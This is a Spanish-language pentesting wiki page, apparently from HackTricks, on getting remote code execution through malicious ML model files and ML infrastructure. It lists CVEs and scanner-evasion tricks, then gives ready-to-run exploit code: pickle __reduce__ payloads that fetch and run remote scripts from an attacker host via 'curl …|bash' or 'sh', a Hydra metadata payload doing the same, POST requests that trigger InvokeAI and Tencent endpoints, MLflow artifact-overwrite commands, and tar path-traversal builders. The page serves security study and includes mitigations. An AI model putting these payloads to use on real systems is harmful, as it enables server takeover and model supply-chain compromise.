# <span class="translation-source-anchor" id="models-rce"></span>Modelos RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Carga de modelos en RCE

Los modelos de aprendizaje automático suelen compartirse en distintos formatos, como ONNX, TensorFlow, PyTorch, etc. Estos modelos pueden cargarse en las máquinas de los desarrolladores o en sistemas de producción para utilizarlos. Por lo general, los modelos no deberían contener código malicioso, pero hay casos en los que pueden utilizarse para ejecutar código arbitrario en el sistema, ya sea como una función prevista o debido a una vulnerabilidad en la biblioteca de carga de modelos.

La siguiente tabla enumera vulnerabilidades representativas de esta categoría:

| **Marco de trabajo / Herramienta**        | **Vulnerabilidad (CVE, si está disponible)**                                                    | **Vector de RCE**                                                                                                                           | **Referencias**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Deserialización insegura en* `torch.load` **(CVE-2025-32434)**                                                              | Un objeto pickle malicioso en un punto de control del modelo permite ejecutar código (eludiendo la protección `weights_only`)                                        | |
| **TorchServe** de PyTorch      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + descarga de modelo malicioso provoca la ejecución de código; RCE mediante deserialización de Java en la API de administración                                        | |
| **Transformadores4Rec de NVIDIA Merlin** | Deserialización insegura de puntos de control mediante `torch.load` **(CVE-2025-23298)**                                           | Un punto de control no confiable activa un reductor de pickle durante `load_model_trainer_states_from_checkpoint` → ejecución de código en el proceso de trabajo de ML            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (gestores de puntos de control de SQLite/Redis) | Inyección SQL + función de extensión MessagePack insegura **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | La clave `filter` controlada por el usuario inyecta sintaxis SQL/de ruta JSON; `UNION SELECT` fabrica una fila de punto de control falsa; luego, la deserialización de `msgpack` importa y ejecuta código Python elegido por el atacante | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (YAML inseguro) <br> **CVE-2024-3660** (capa Lambda de Keras)                                                      | Cargar un modelo desde YAML usa `yaml.unsafe_load` (ejecución de código) <br> Cargar un modelo con una capa **Lambda** ejecuta código Python arbitrario          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (análisis de TFLite)                                                                                          | Un modelo `.tflite` manipulado provoca un desbordamiento de enteros → corrupción del heap (posible ejecución remota de código)                                                      | |
| **Scikit-learn** (en Python)   | **CVE-2020-13092** (joblib/serialización con pickle)                                                                                           | Cargar un modelo mediante `joblib.load` ejecuta pickle con la carga útil `__reduce__` del atacante                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (`np.load` inseguro) *en disputa*                                                                              | `numpy.load` permitía por defecto matrices de objetos serializadas con pickle: un archivo `.npy/.npz` malicioso provoca ejecución de código                                            | |
| **ONNX / Entorno de ejecución de ONNX**     | **CVE-2022-25882** (traversal de directorios) <br> **CVE-2024-5187** (traversal de tar)                                                    | La ruta de pesos externos del modelo ONNX puede escapar del directorio (leer archivos arbitrarios) <br> Un archivo tar de modelo ONNX malicioso puede sobrescribir archivos arbitrarios (lo que puede llevar a la ejecución remota de código) | |
| ONNX Runtime (riesgo de diseño)  | *(Sin CVE)* Operadores personalizados / flujo de control de ONNX                                                                                    | Un modelo con un operador personalizado requiere cargar código nativo del atacante; los grafos de modelos complejos abusan de la lógica para ejecutar cálculos no previstos   | |
| **Servidor NVIDIA Triton**    | **CVE-2023-31036** (traversal de rutas)                                                                                          | Usar la API de carga de modelos con `--model-control` habilitado permite el traversal de rutas relativas para escribir archivos (p. ej., sobrescribir `.bashrc` para lograr ejecución remota de código)    | |
| **GGML (formato GGUF)**      | **CVE-2024-25664 … 25668** (múltiples desbordamientos del heap)                                                                         | Un archivo de modelo GGUF malformado provoca desbordamientos del búfer del heap en el analizador, lo que permite la ejecución de código arbitrario en el sistema de la víctima                     | |
| **Keras (formatos anteriores)**   | *(Sin CVE nuevo)* Modelo Keras H5 heredado                                                                                         | Un modelo HDF5 (`.h5`) malicioso con código en una capa Lambda sigue ejecutándose al cargarlo (safe_mode de Keras no cubre el formato anterior: «ataque de degradación») | |
| **Otros** (general)        | *Falla de diseño* : serialización Pickle                                                                                         | Muchas herramientas de ML (p. ej., formatos de modelo basados en pickle y `pickle.load` de Python) ejecutan código arbitrario incrustado en archivos de modelo, salvo que se adopten medidas de mitigación. | |
| **NeMo / uni2TS / FlexTok (con Hydra)** | Metadatos no confiables pasados a `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Los metadatos o la configuración del modelo controlados por el atacante asignan a `_target_` una función invocable arbitraria (p. ej., `builtins.exec`) → se ejecuta durante la carga, incluso con formatos «seguros» (`.safetensors`, `.nemo`, `config.json` del repositorio) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Además, existen algunos modelos basados en pickle de Python, como los que usa [PyTorch](https://github.com/pytorch/pytorch/security), que pueden servir para ejecutar código arbitrario en el sistema si no se cargan con `weights_only=True`. Por eso, cualquier modelo basado en pickle podría ser especialmente susceptible a este tipo de ataques, aunque no aparezca en la tabla anterior.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Evitar las comprobaciones estáticas en los puntos de control basados en pickle

Una ruta de carga de modelos que llama a `pickle.load()`, `joblib.load()` o `torch.load(..., weights_only=False)` sin restricciones es un punto de ejecución, no un mero analizador.<sup>[[22]](#references)</sup> En PyTorch 2.6, `torch.load()` usa `weights_only=True` de forma predeterminada cuando no se proporciona un módulo pickle personalizado; los ejemplos siguientes requieren un cargador sin restricciones o una aplicación que desactive esta protección para cargar un objeto no compatible.<sup>[[4]](#references)</sup> Un resultado limpio en el análisis estático no cambia ese límite.<sup>[[21]](#references)</sup>

Consulta [Deserialización de pickle en Python](../pentesting-web/deserialization/#pickle) para conocer el elemento básico `__reduce__` y [la lista de permitidos de importación de ML de Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) para las comprobaciones de importación en tiempo de ejecución.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Registrar una función invocable y, luego, resolverla con `EXT2`

Un pickle puede invocar `copyreg.add_extension` mediante `REDUCE` y registrar un par de módulo y nombre con un código de extensión numérico elegido por el atacante. Una llamada posterior a `EXT2` resuelve ese código en la función invocable, que otra llamada a `REDUCE` puede invocar. Por lo tanto, la función invocable crítica no es el operando de un código de operación `GLOBAL` ni `STACK_GLOBAL`. Binarly lo demostró con `multiprocessing.util.spawnv_passfds`; cuatro de los cinco analizadores evaluados no lo detectaron, mientras que SaferPickle sí lo hizo. La modificación del registro y la resolución de `EXT2` ocurren dentro de la misma operación de deserialización.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Este es un esquema de códigos de operación, no un punto de control completo: el cargador externo debe aceptar el flujo pickle que lo contiene. Un escáner que solo busca funciones invocables peligrosas en los operandos `GLOBAL` no detecta la búsqueda posterior; un escáner sin compatibilidad con `EXT2` puede fallar antes de emitir un veredicto. Aun así, una lista de permitidos estricta podría rechazar `copyreg.add_extension` en sí.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Ocultar tipos de objetos de código construidos tras funciones ordinarias

Otra cadena de pickle puede obtener `FunctionType` de `type(copy.copy)` y `CodeType` de `type(copy.copy.__code__)`, luego construir un objeto de código a partir del bytecode proporcionado, envolverlo como función y llamarlo. La variante publicada obtiene `__code__` mediante `operator.methodcaller('__getattribute__', '__code__')`, por lo que el pickle no necesita importar ninguno de los dos constructores por nombre. La disposición de campos de `CodeType(...)` y el bytecode dependen de la versión de CPython; una carga útil creada para otro intérprete puede fallar antes de ejecutarse. SaferPickle también marcó el ejemplo demostrado, pero lo rebajó a `suspicious`; los otros cuatro escáneres evaluados no lo detectaron.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Activar una segunda carga del modelo desde un argumento de pickle

Un pickle externo puede llamar a `torch.storage._load_from_bytes` con un modelo serializado proporcionado por un atacante como argumento. Esa función llama a `torch.load(io.BytesIO(b), weights_only=False)`, por lo que el modelo anidado se deserializa sin la restricción de solo pesos, aunque para un escáner de opcodes de nivel superior parezca que se pasan bytes a una única función invocable. La carga externa debe permitir esa función invocable; `weights_only=True` no hace que automáticamente el pickle externo la acepte. Los escáneres que no examinan recursivamente los bytes anidados pueden pasar por alto la cadena interna `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Resolver un nombre de módulo de pickle heredado durante la carga

Para protocolos de pickle anteriores a 3, el valor predeterminado de Python, `fix_imports=True`, convierte una referencia `GLOBAL` a `commands.run` en `subprocess.run` mediante `_compat_pickle.IMPORT_MAPPING`. Por lo tanto, un escáner que compare la cadena literal del módulo con una lista de denegación de `subprocess` puede no detectar la función invocable en tiempo de ejecución. Esto requiere un cargador que conserve la asignación de compatibilidad y acepte los argumentos de llamada resultantes.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Hacer pasar un punto de control que no sea ZIP por un escáner exclusivo para ZIP

La selección del formato puede fallar independientemente de la inspección de opcodes: Binarly descubrió que ModelScan 0.8.8 dirigía los archivos `.bin`, `.pt`, `.pth` y `.ckpt` a un escáner de PyTorch específico para ZIP y omitía un flujo de pickle que no era ZIP, en vez de recurrir a su escáner de pickle simple. También documentó un diseño heredado de modelo TAR que `torch.load()` acepta, pero que ModelScan y JFrog no inspeccionaron. Estas son brechas específicas de versiones de los escáneres, no características de todos los escáneres de modelos.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Ejecutar código antes de que un analizador estático llegue a una cola mal formada

Un escáner que recorre por completo un pickle con `pickletools.genops()` puede generar un error al encontrar un opcode truncado después de un `REDUCE` válido. El deserializador sin restricciones ya ha invocado la función antes de encontrar esa cola, aunque la carga completa termine generando una excepción. El ejemplo reportado colocó un `BINUNICODE` truncado inmediatamente después del `REDUCE` ejecutable, lo que hizo que `pickletools.genops()` fallara cuando ya se había producido el efecto secundario de escribir el archivo. Esto elude un escáner solo si este considera que el error de análisis sintáctico no es peligroso o se salta el archivo. Solo es útil cuando el efecto secundario importa sin que se devuelva correctamente un modelo; un objetivo que requiera una carga completada puede rechazar el artefacto.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Metadatos de Hydra → RCE (también funciona con safetensors)

`hydra.utils.instantiate()` importa y llama a cualquier `_target_` con notación de puntos en un objeto de configuración o metadatos. Cuando bibliotecas como Hugging Face Transformers pasan **metadatos de modelos no confiables** a `instantiate()`, un atacante puede proporcionar una función invocable y argumentos que se ejecutan inmediatamente durante la carga del modelo (no se requiere pickle).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Ejemplo de carga útil (funciona en `.nemo` de `model_config.yaml`, en `config.json` del repositorio o en `__metadata__` dentro de `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Puntos clave:
- Se activa antes de la inicialización del modelo en `restore_from/from_pretrained` de NeMo, en los codificadores de Hugging Face de uni2TS y en los cargadores de FlexTok.
- La lista de bloqueo de cadenas de Hydra se puede eludir mediante rutas de importación alternativas (p. ej., `enum.bltns.eval`) o nombres resueltos por la aplicación (p. ej., `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok también analiza metadatos convertidos en cadenas con `ast.literal_eval`, lo que permite una denegación de servicio (sobrecarga de CPU/memoria) antes de la llamada a Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE en InvokeAI mediante `torch.load` (CVE-2024-12029)

`InvokeAI` es una popular interfaz web de código abierto para Stable-Diffusion. Las versiones **5.3.1 – 5.4.2** exponen el endpoint REST `/api/v2/models/install`, que permite a los usuarios descargar y cargar modelos desde URL arbitrarias.<sup>[[1]](#references)</sup>

Internamente, el endpoint acaba llamando a:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Cuando el archivo proporcionado es un **punto de control de PyTorch (`*.ckpt`)**, `torch.load` realiza una **deserialización de pickle**.  Como el contenido procede directamente de la URL controlada por el usuario, un atacante puede insertar un objeto malicioso con un método `__reduce__` personalizado dentro del punto de control; el método se ejecuta **durante la deserialización**, lo que permite la **ejecución remota de código (RCE)** en el servidor de InvokeAI.

La vulnerabilidad recibió el identificador **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Guía práctica de explotación

1. Crear un punto de control malicioso:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Aloja `payload.ckpt` en un servidor HTTP que controles (p. ej., `http://ATTACKER/payload.ckpt`).
3. Activar el endpoint vulnerable (no se requiere autenticación):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Cuando InvokeAI descarga el archivo, llama a `torch.load()` → se ejecuta el gadget `os.system` y el atacante obtiene ejecución de código en el contexto del proceso de InvokeAI.

Exploit listo para usar: el módulo de **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` automatiza todo el proceso.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Condiciones

•  InvokeAI 5.3.1-5.4.2 (la opción de análisis está desactivada de forma predeterminada: **false**)
•  `/api/v2/models/install` accesible para el atacante
•  El proceso tiene permisos para ejecutar comandos de shell

#### <span class="translation-source-anchor" id="mitigations"></span>Medidas de mitigación

* Actualiza a **InvokeAI ≥ 5.4.3** : el parche establece `scan=True` de forma predeterminada y analiza en busca de malware antes de deserializar.<sup>[[2]](#references)</sup>
* Para los diccionarios de estado de tensores, usa la API documentada `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Esto restringe la deserialización con pickle, pero no evita la denegación de servicio.<sup>[[4]](#references)</sup>
* Aplica listas de permitidos o firmas a las fuentes de modelos y ejecuta el servicio con los mínimos privilegios.

> ⚠️ Recuerda que **cualquier** formato basado en pickle de Python (incluidos muchos archivos `.pt`, `.pkl`, `.ckpt` y `.pth`) es intrínsecamente inseguro de deserializar si proviene de fuentes no confiables.

---

Para las versiones anteriores de InvokeAI que estén detrás de un proxy inverso, añade estas reglas a la ubicación existente del proxy de instalación de modelos. Nginx se detiene en la primera regla coincidente, por lo que la lista de permitidos de CI debe preceder a `deny all`; invertir el orden también bloquea a los clientes de CI.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 Ejecución remota de código (RCE) en NVIDIA Merlin Transformers4Rec mediante `torch.load` inseguro (CVE-2025-23298)

Transformers4Rec de NVIDIA (parte de Merlin) exponía un cargador de puntos de control inseguro que llamaba directamente a `torch.load()` con rutas proporcionadas por el usuario. Como `torch.load` depende de `pickle` de Python, un punto de control controlado por un atacante puede ejecutar código arbitrario mediante un reductor durante la deserialización.<sup>[[5]](#references)</sup>

Ruta vulnerable (antes de la corrección): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Por qué esto permite la ejecución remota de código (RCE): en pickle de Python, un objeto puede definir un reductor (`__reduce__`/`__setstate__`) que devuelve una función invocable y sus argumentos. La función se ejecuta durante la deserialización del pickle. Si ese objeto está presente en un punto de control, se ejecuta antes de que se utilicen los pesos.

Ejemplo mínimo de punto de control malicioso:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Vectores de distribución y alcance del impacto:
- Puntos de control o modelos troyanizados compartidos mediante repositorios, buckets o registros de artefactos
- Canalizaciones automatizadas de reanudación o implementación que cargan puntos de control automáticamente
- La ejecución se produce dentro de los procesos de trabajo de entrenamiento o inferencia, a menudo con privilegios elevados (por ejemplo, como root en contenedores)

Corrección: el commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) sustituyó la llamada directa a `torch.load()` por un deserializador restringido con lista de permitidos, implementado en `transformers4rec/utils/serialization.py`. El nuevo cargador valida los tipos y campos e impide que se invoquen funciones arbitrarias durante la carga.<sup>[[7]](#references)</sup>

Recomendaciones de seguridad específicas para los puntos de control de PyTorch:
- No deserialices con pickle datos que no sean de confianza. Siempre que sea posible, prefiere formatos no ejecutables como [Safetensors](https://huggingface.co/docs/safetensors/index) u ONNX.
- Si debes usar la serialización de PyTorch, asegúrate de establecer `weights_only=True` (disponible en versiones recientes de PyTorch) o utiliza un deserializador personalizado con lista de permitidos, similar al parche de Transformers4Rec.<sup>[[4]](#references)</sup>
- Verifica la procedencia y las firmas de los modelos, y ejecuta la deserialización en un entorno aislado (seccomp/AppArmor; usuario sin privilegios de root; sistema de archivos restringido y sin acceso saliente a la red).
- Vigila la creación de procesos secundarios inesperados por parte de los servicios de ML al cargar puntos de control; rastrea el uso de `torch.load()`/`pickle`.

Referencias a la prueba de concepto y a las versiones vulnerables y corregidas:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Cargador vulnerable anterior al parche: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC de punto de control malicioso: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Cargador posterior al parche: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Ejemplo: crear un modelo PyTorch malicioso

- Crea el modelo:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Carga el modelo:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Deserialización en Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Tencent FaceDetection-DSFD expone un endpoint `resnet` que deserializa datos controlados por el usuario. ZDI confirmó que un atacante remoto puede obligar a una víctima a cargar una página o archivo malicioso, hacer que envíe un objeto serializado manipulado a ese endpoint y activar la deserialización como `root`, lo que lleva al control total del sistema.

El flujo del exploit refleja el abuso habitual de pickle:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Cualquier gadget accesible durante la deserialización (constructores, `__setstate__`, callbacks del framework, etc.) puede usarse como arma de la misma manera, independientemente de si el transporte fue HTTP, WebSocket o un archivo depositado en un directorio supervisado.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>Inyección SQLi en el punto de control de LangGraph → RCE mediante MessagePack

Esta cadena de ataque es interesante porque el atacante **no necesita subir un archivo de modelo malicioso**. En su lugar, la aplicación expone una **API de persistencia de agentes de IA** (`get_state_history(..., filter=...)`) y la entrada del usuario llega al generador de consultas del punto de control.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Inyección SQLi estructural en filtros de metadatos

Un patrón vulnerable de SQLite tenía este aspecto:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

El valor se enlaza más adelante, pero `query_key` se concatena en la **cadena de ruta JSON**, por lo que un `'` dentro de la clave del diccionario sale de `'$.{query_key}'` e inyecta SQL. La misma lección se aplica a **rutas JSON, identificadores, operadores, `LIMIT` y campos TTL**: los marcadores de posición solo protegen los valores, no la sintaxis estructural de la consulta.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` puede apuntar a sumideros posteriores, no solo al robo de datos

La consulta devuelve `type` y bytes `checkpoint` serializados, que luego se consumen como:

```python
self.serde.loads_typed((type, checkpoint))
```

Esto significa que una inyección SQLi en la cláusula `WHERE` puede inyectar una **fila de resultado falsa**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Si el código posterior analiza, deserializa, escribe o ejecuta alguna columna seleccionada, asigna esas columnas a sus sumideros. En este caso, la fila falsa convierte la inyección SQLi en **deserialización controlada por el atacante**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Los hooks de extensión inseguros de MessagePack equivalen a gadgets de código

La ruta `msgpack` de LangGraph usaba un hook de extensión personalizado que desempaquetaba una tupla anidada y ejecutaba:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Así, un objeto de extensión MessagePack que codifique algo equivalente a `("os", "system", "id > /tmp/pwned")` importa `os`, resuelve `system` y ejecuta el comando. Al revisar frameworks de IA, inspecciona los **revivificadores personalizados de MessagePack/JSON/pickle** en busca de importaciones dinámicas, reflexión o ejecución arbitraria de funciones invocables.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Patrón práctico de auditoría para frameworks de agentes

Revisa cualquier entrada controlada por el usuario que llegue a:
- API de historial de estado / memoria / reproducción / listado de puntos de control
- constructores de filtros estructurados que generan SQL o fragmentos de consulta de Redis
- deserializadores personalizados (`pickle`, `msgpack`, hooks de objetos de `json`, constructores de YAML)
- rutas de recuperación que confían en las filas devueltas por la capa de persistencia

Esta cadena específica afectó a implementaciones autohospedadas de LangGraph que usaban puntos de control de **SQLite** o **Redis** cuando usuarios no confiables podían controlar `filter`. Las versiones corregidas indicadas en la divulgación fueron `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` y `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Sobrescritura de artefactos de MLflow PyFunc para lograr ejecución remota de código mediante pickle

Un MLflow PyFunc creado a partir de un `PythonModel` puede almacenar el objeto serializado como `python_model.pkl`. Los metadatos del modelo identifican `mlflow.pyfunc.model` como su cargador, y la implementación de MLflow usa este nombre de archivo para el modelo Python guardado. Por consiguiente, el acceso de escritura al almacén de artefactos puede convertirse en ejecución de código en otra aplicación que posteriormente cargue el modelo.<sup>[[17]](#references)[[18]](#references)</sup>

La cadena útil es **permiso de escritura en los artefactos → reemplazar el pickle → hacer que un consumidor de inferencia lo vuelva a cargar**. Para un experimento que use una raíz `mlflow-artifacts:/...` mediante proxy, enumera la ruta del experimento, la ejecución y el artefacto del modelo. El servidor de seguimiento expone `GET` y `PUT` en `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Un reductor mínimo puede ejecutar un comando en cuanto el consumidor deserializa el artefacto con pickle. Generar la carga útil con la versión de Python declarada en `MLmodel` evita problemas de compatibilidad.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Activa la operación que **carga el modelo existente**, como una predicción, una evaluación o una implementación. No vuelvas a entrenar primero, porque el entrenamiento podría reemplazar el artefacto malicioso por un modelo nuevo. Un error de la aplicación no descarta la explotación: el reductor devuelve el estado de salida entero del comando en lugar de un modelo utilizable. Empieza con un efecto secundario observable, como una llamada de retorno ICMP o HTTP, y luego sustitúyelo por la carga útil final.<sup>[[20]](#references)</sup>

Durante la evaluación, distingue entre el permiso para crear una ejecución y el permiso para sobrescribir artefactos que pertenecen a otra ejecución. Revisa la autenticación y los permisos de actualización por ejecución, inspecciona las modificaciones inesperadas de `python_model.pkl` y considera la procedencia e integridad del modelo como parte del límite de ejecución. El código actual de MLflow también permite establecer `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` y recomienda artefactos de modelos basados en código en lugar de cargar datos cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Servidores de modelos expuestos e infraestructura de aprendizaje automático

Cargar un modelo malicioso no es la única forma de ejecutar código en la infraestructura de aprendizaje automático. Las API de envío de trabajos, los endpoints de validación de código y las descargas del registro de modelos de servicios de IA autohospedados pueden conducir a la ejecución de código sin necesidad de ningún archivo de modelo. Consulta [Servicios de IA autohospedados expuestos](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Modelos y recorrido de rutas

Como se comenta en [**esta entrada del blog**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), la mayoría de los formatos de modelo que usan distintos marcos de IA se basan en archivos comprimidos, normalmente `.zip`. Por lo tanto, podría ser posible abusar de estos formatos para realizar ataques de recorrido de rutas y leer archivos arbitrarios del sistema en el que se carga el modelo.<sup>[[16]](#references)</sup>

Por ejemplo, con el siguiente código puedes crear un modelo que, al cargarse, creará un archivo en el directorio `/tmp`:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

O, con el siguiente código, puedes crear un modelo que, al cargarse, creará un enlace simbólico al directorio `/tmp`:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Análisis en profundidad: deserialización de .keras y búsqueda de gadgets

Para obtener una guía específica sobre los aspectos internos de .keras, la ejecución remota de código (RCE) mediante la capa Lambda, el problema de importación arbitraria en las versiones ≤ 3.8 y la búsqueda de gadgets tras la corrección dentro de la lista de permitidos, consulta:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Blog de OffSec – «CVE-2024-12029: deserialización de datos no confiables en InvokeAI»](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Commit de la corrección de InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Documentación del módulo de Metasploit de Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch: consideraciones de seguridad para torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
